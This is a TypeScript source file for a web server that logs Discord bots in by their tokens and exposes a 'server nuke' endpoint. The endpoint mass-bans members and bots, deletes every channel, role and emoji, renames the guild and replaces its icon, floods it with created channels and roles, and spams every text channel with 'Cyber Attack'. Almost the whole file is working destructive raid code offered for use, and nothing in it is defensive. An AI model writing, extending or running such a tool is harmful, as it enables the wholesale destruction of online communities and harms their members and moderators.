import express from "express";
import { createServer as createViteServer } from "vite";
import path from "path";
import cors from "cors";
import { Client, GatewayIntentBits, PermissionsBitField } from "discord.js";

async function startServer() {
  const app = express();
  const PORT = 3000;

  app.use(cors());
  app.use(express.json());

  // Store active bot clients
  const activeBots: Map<string, Client> = new Map();

  // API Routes
  app.post("/api/bot/login", async (req, res) => {
    const { token } = req.body;
    if (!token) return res.status(400).json({ error: "Token is required" });

    try {
      if (activeBots.has(token)) {
        const existingClient = activeBots.get(token);
        return res.json({ 
          success: true, 
          user: existingClient?.user?.tag,
          guilds: existingClient?.guilds.cache.map(g => ({ id: g.id, name: g.name }))
        });
      }

      const client = new Client({
        intents: [
          GatewayIntentBits.Guilds,
          GatewayIntentBits.GuildMembers,
          GatewayIntentBits.GuildMessages,
          GatewayIntentBits.MessageContent,
        ],
      });

      await client.login(token);
      activeBots.set(token, client);

      client.on("ready", () => {
        console.log(`Bot logged in as ${client.user?.tag}`);
      });

      res.json({ 
        success: true, 
        user: client.user?.tag,
        guilds: client.guilds.cache.map(g => ({ id: g.id, name: g.name }))
      });
    } catch (error: any) {
      res.status(401).json({ error: "Invalid token or connection failed" });
    }
  });

  app.post("/api/bot/action", async (req, res) => {
    const { token, guildId, action, data } = req.body;
    const client = activeBots.get(token);

    if (!client) return res.status(401).json({ error: "Bot not logged in" });

    const guild = client.guilds.cache.get(guildId);
    if (!guild) return res.status(404).json({ error: "Guild not found" });

    try {
      switch (action) {
        case "ban_members":
          const members = await guild.members.fetch();
          members.forEach(m => {
            if (m.bannable) m.ban({ reason: "Cyber Action" }).catch(() => {});
          });
          break;

        case "ban_bots":
          const allMembers = await guild.members.fetch();
          allMembers.filter(m => m.user.bot && m.id !== client.user?.id).forEach(m => {
            if (m.bannable) m.ban({ reason: "Cyber Action" }).catch(() => {});
          });
          break;

        case "delete_channels":
          guild.channels.cache.forEach(c => c.delete().catch(() => {}));
          break;

        case "delete_roles":
          guild.roles.cache.forEach(r => {
            if (r.editable && r.name !== "@everyone") r.delete().catch(() => {});
          });
          break;

        case "delete_emojis":
          guild.emojis.cache.forEach(e => e.delete().catch(() => {}));
          break;

        case "change_name":
          await guild.setName(data.name);
          break;

        case "change_icon":
          await guild.setIcon(data.url);
          break;

        case "create_roles":
          for (let i = 0; i < (data.count || 1); i++) {
            await guild.roles.create({ name: data.name || "Cyber", color: "Green" }).catch(() => {});
          }
          break;

        case "create_channels":
          for (let i = 0; i < (data.count || 1); i++) {
            await guild.channels.create({ name: data.name || "cyber-room" }).catch(() => {});
          }
          break;

        case "spam_channels":
          guild.channels.cache.forEach(async (c) => {
            if (c.isTextBased()) {
              for (let i = 0; i < (data.count || 1); i++) {
                await c.send(data.message || "Cyber Attack").catch(() => {});
              }
            }
          });
          break;

        default:
          return res.status(400).json({ error: "Unknown action" });
      }

      res.json({ success: true });
    } catch (error: any) {
      res.status(500).json({ error: error.message });
    }
  });

  // Vite middleware for development
  if (process.env.NODE_ENV !== "production") {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: "spa",
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), "dist");
    app.use(express.static(distPath));
    app.get("*", (req, res) => {
      res.sendFile(path.join(distPath, "index.html"));
    });
  }

  app.listen(PORT, "0.0.0.0", () => {
    console.log(`Server running on http://localhost:${PORT}`);
  });
}

startServer();
